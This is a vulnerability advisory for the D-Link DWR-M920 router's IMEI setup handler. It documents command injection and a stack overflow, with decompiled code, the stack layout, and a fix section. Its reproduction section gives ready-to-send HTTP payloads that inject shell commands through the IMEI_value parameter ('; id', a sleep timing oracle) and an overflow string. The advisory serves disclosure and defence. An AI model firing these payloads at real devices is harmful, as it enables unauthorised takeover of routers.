vendor: D-Link

product: DWR-M920

version: v1.1.5 / v1.1.7

# type: Command Injection and  Stack Buffer Overflow 

---

## Vulnerability Description

The `/boafrm/formIMEISetup` handler in the boa web server contains **five independent OS command injection vulnerabilities** and **one stack buffer overflow**, all reachable through the `IMEI_value` POST parameter. The parameter is read from the HTTP request and passed directly into `sprintf()` with an AT command format string, then executed via `system()` — without any sanitization, filtering, or length validation.

Each injection path is gated by a MIB module/lookup ID pair (`sub_412DA0`), which identifies the installed modem module (Quectel, Fibocom, Gosuncn, etc.). On a device with a supported modem, the matching path activates and the attacker-supplied `IMEI_value` flows into the shell.

---

## Root Cause Analysis

### Handler Entry Point

The handler function `sub_41D538` at `0x0041D538` is registered in boa's form handler table as `formIMEISetup`. It receives the HTTP request context via `a1` and extracts POST parameters using `sub_40FF3C`.

### Step 1 — MIB Module Identification

```c
int module_id = 0;
int lookup_id = 0;
sub_412DA0(&module_id, &lookup_id);
```

`sub_412DA0` reads two MIB keys from the device's flash configuration. Together they identify which 4G modem module is installed. The values are vendor-specific and set during manufacturing.

### Step 2 — User Input Extraction

```c
const char *IMEI_value = (const char *)sub_40FF3C(a1, "IMEI_value", "");
```

`sub_40FF3C` reads the `IMEI_value` POST parameter from the HTTP request body. If not present, an empty string is returned. **No validation, sanitization, or length check is performed.**

### Step 3 — Modem-Specific Dispatch

The handler uses a `switch` statement on `module_id` to select the correct AT command format string for the installed modem:

```c
if (module_id != 7694) {
    switch (module_id) {
        case 11388:  // Quectel
            if (lookup_id != 24581) goto done;
            sprintf(buf, "at-cmd 'at+egmr=1,7,\"%s\"'", IMEI_value);
            system(buf);
            break;
        case 11447:  // GSN
            if (lookup_id != 1) goto done;
            sprintf(buf, "at-cmd 'AT+GSN=\"%s\"'", IMEI_value);
            system(buf);
            break;
        case 11758:  // LCTSN
            if (lookup_id < 19799 || lookup_id > 19800) goto done;
            sprintf(buf, "at-cmd 'at+lctsn=1,7,\"%s\"'", IMEI_value);
            system(buf);
            break;
        case 4742:   // MRD_IMEI
            if (lookup_id != 20029) goto done;
            sprintf(buf, "at-cmd 'AT*MRD_IMEI=W,0101,12NOV2010,%s'", IMEI_value);
            system(buf);
            break;
        default:
            goto done;
    }
} else {
    // module_id == 7694 — SIMEI
    if (lookup_id != 36881) goto done;
    sprintf(buf, "at-cmd AT+SIMEI=%s", IMEI_value);
    system(buf);
}
```

### Step 4 — Why It's Injectable

The `IMEI_value` is interpolated directly into the AT command string via `sprintf()` with `%s`, then the entire string is passed to `system()`. The `system()` call invokes `/bin/sh -c <string>`, which parses shell metacharacters.

**For Paths 1-3** (Quectel, GSN, LCTSN): The `IMEI_value` appears inside single quotes in the AT command:

```
at-cmd 'at+egmr=1,7,"<IMEI_value>"'
```

Breaking out requires closing the single quote with `'`, injecting a command, then commenting the remainder with `#`:

```
'; id #
→ at-cmd 'at+egmr=1,7,"'; id #"'
```

The shell sees: `at-cmd 'at+egmr=1,7,"'` (fails) → `;` → `id` (executes) → `#` (comment).

**For Paths 4-5** (MRD_IMEI, SIMEI): No quoting wraps the IMEI value — direct semicolon injection:

```
; id #
→ at-cmd AT+SIMEI=; id #
```

### Step 5 — Stack Buffer Overflow

The destination buffer `buf` (`v6`) is declared as `char v6[128]` on the stack at `sp+0x118`. The `sprintf()` calls use `%s` substitution with **no length limit**, allowing `IMEI_value` to write past the 128-byte boundary.

| Path | Format String (fixed portion)                        | Overflow Threshold |
| :--: | ---------------------------------------------------- | :----------------: |
|  1   | `at-cmd 'at+egmr=1,7,"…"'` (26 bytes)                |   **103+ bytes**   |
|  2   | `at-cmd 'AT+GSN="…"'` (19 bytes)                     |   **110+ bytes**   |
|  3   | `at-cmd 'at+lctsn=1,7,"…"'` (26 bytes)               |   **103+ bytes**   |
|  4   | `at-cmd 'AT*MRD_IMEI=W,0101,12NOV2010,…'` (42 bytes) |   **87+ bytes**    |
|  5   | `at-cmd AT+SIMEI=…` (17 bytes)                       |   **112+ bytes**   |

**Stack frame layout:** `v5[256] → v6[128] → v7[100] → lookup_id → module_id → RA`

- `v6` overflow first corrupts `v7` (error message buffer)
- At ~160 bytes it reaches `lookup_id` / `module_id`
- At ~244 bytes it overwrites the saved return address

**Exploitation context:** No stack canary (`__stack_chk_fail` absent from boa), no ASLR (embedded MIPS firmware at fixed addresses).

---

## Reproduction

### Pre-requisites

- DWR-M920 with a supported 4G modem installed
- Valid Boa session cookie (`webuicookie`)
- Preload `imei.htm` before POST

### Path 5 — SIMEI (no quote breakout)

```http
POST /boafrm/formIMEISetup HTTP/1.1
Host: 192.168.0.1
Cookie: webuicookie=<session>
Content-Type: application/x-www-form-urlencoded

IMEI_value=; id > /tmp/imei_pwned #&submit-url=/imei.htm
```

### Path 1 — Quectel EGMR (single-quote breakout)

```http
POST /boafrm/formIMEISetup HTTP/1.1
Host: 192.168.0.1
Cookie: webuicookie=<session>
Content-Type: application/x-www-form-urlencoded

IMEI_value='; id > /tmp/imei_pwned #&submit-url=/imei.htm
```

### Sleep Oracle (blind verification)

```http
POST /boafrm/formIMEISetup HTTP/1.1
Host: 192.168.0.1
Cookie: webuicookie=<session>
Content-Type: application/x-www-form-urlencoded

IMEI_value=; sleep 5 #&submit-url=/imei.htm
```

Normal response: <0.5s. Injected response: ~5.5s. Time delta >3s confirms RCE.

### Stack Overflow (Path 5, 120 bytes)

```http
POST /boafrm/formIMEISetup HTTP/1.1
Host: 192.168.0.1
Cookie: webuicookie=<session>
Content-Type: application/x-www-form-urlencoded

IMEI_value=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA&submit-url=/imei.htm
```

boa crash or abnormal response confirms overflow.

---

## Fix

**Input validation:**

- Restrict `IMEI_value` to exactly 15 decimal digits (`^[0-9]{15}$`)
- Reject shell metacharacters: `` ; | & $ ` ' " ( ) < > \n ``

**Safe API usage:**

- Replace `sprintf(buf, ...)` with `snprintf(buf, sizeof(buf), ...)` to prevent overflow
- Replace `system(buf)` with `execve("/usr/bin/at-cmd", args, env)` to avoid shell interpretation
